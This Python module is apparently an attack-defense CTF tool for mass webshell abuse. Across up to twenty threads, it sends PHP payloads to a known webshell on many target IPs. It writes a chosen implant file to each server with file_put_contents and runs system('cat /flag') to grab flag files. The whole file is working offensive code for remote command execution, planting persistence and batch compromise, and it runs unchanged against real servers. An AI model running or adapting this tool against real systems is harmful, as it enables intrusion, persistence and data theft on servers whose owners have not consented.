import re
import requests
import concurrent.futures
from dataclasses import dataclass, field
from typing import List, Optional, Callable

FLAG_PATTERN = re.compile(r'flag\{[^}]+\}', re.IGNORECASE)

DEFAULT_FLAG_PATH = '/flag'


@dataclass
class ImplantResult:
    ip: str
    port: int
    success: bool
    flag: str = ''
    error: str = ''


def _build_php_upload_payload(remote_path: str, content: str) -> str:
    """Build PHP code that writes a file to disk via file_put_contents."""
    # Escape for PHP string
    escaped = content.replace('\\', '\\\\').replace("'", "\\'")
    return f"file_put_contents('{remote_path}','{escaped}');"


def exec_webshell(
    ip: str, port: int,
    shell_web_path: str, shell_method: str, shell_param: str,
    php_payload: str,
    timeout: int = 8,
) -> tuple:
    """Send a PHP payload to a webshell. Returns (response_text, status_code)."""
    url = f"http://{ip}:{port}{shell_web_path}"
    if shell_method.upper() in ('POST', 'REQUEST'):
        r = requests.post(url, data={shell_param: php_payload}, timeout=timeout)
    else:
        r = requests.get(url, params={shell_param: php_payload}, timeout=timeout)
    return r.text, r.status_code


def implant_single(
    ip: str, port: int,
    shell_web_path: str, shell_method: str, shell_param: str,
    implant_content: str, implant_remote_path: str,
    also_get_flag: bool = True,
    flag_path: str = DEFAULT_FLAG_PATH,
    timeout: int = 8,
) -> ImplantResult:
    """
    Use a known webshell on target to:
    1. Upload our custom implant file
    2. Optionally grab flag
    """
    result = ImplantResult(ip=ip, port=port, success=False)
    base = f"http://{ip}:{port}"
    url = base + shell_web_path

    # Step 1: Upload implant
    php_code = _build_php_upload_payload(implant_remote_path, implant_content)
    try:
        if shell_method.upper() in ('POST', 'REQUEST'):
            r = requests.post(url, data={shell_param: php_code}, timeout=timeout)
        else:
            r = requests.get(url, params={shell_param: php_code}, timeout=timeout)

        if r.status_code not in (200, 302):
            result.error = f"HTTP {r.status_code}"
            return result

        # Step 3: Get flag
        if also_get_flag:
            flag_cmd = f"system('cat {flag_path} 2>/dev/null');"
            if shell_method.upper() in ('POST', 'REQUEST'):
                r2 = requests.post(url, data={shell_param: flag_cmd}, timeout=timeout)
            else:
                r2 = requests.get(url, params={shell_param: flag_cmd}, timeout=timeout)
            flags = FLAG_PATTERN.findall(r2.text)
            if flags:
                result.flag = flags[0]

        result.success = True
    except Exception as e:
        result.error = str(e)

    return result


def batch_implant(
    ips: List[str],
    port: int,
    shell_web_path: str,
    shell_method: str,
    shell_param: str,
    implant_content: str,
    implant_remote_path: str,
    also_get_flag: bool = True,
    flag_path: str = DEFAULT_FLAG_PATH,
    timeout: int = 8,
    max_workers: int = 20,
    progress_fn: Optional[Callable] = None,
) -> List[ImplantResult]:
    results = []

    def _do(ip):
        r = implant_single(
            ip, port, shell_web_path, shell_method, shell_param,
            implant_content, implant_remote_path, also_get_flag, flag_path, timeout,
        )
        if progress_fn:
            progress_fn(r)
        return r

    with concurrent.futures.ThreadPoolExecutor(max_workers=max_workers) as ex:
        futures = {ex.submit(_do, ip): ip for ip in ips}
        for f in concurrent.futures.as_completed(futures):
            try:
                results.append(f.result())
            except Exception:
                pass

    return results
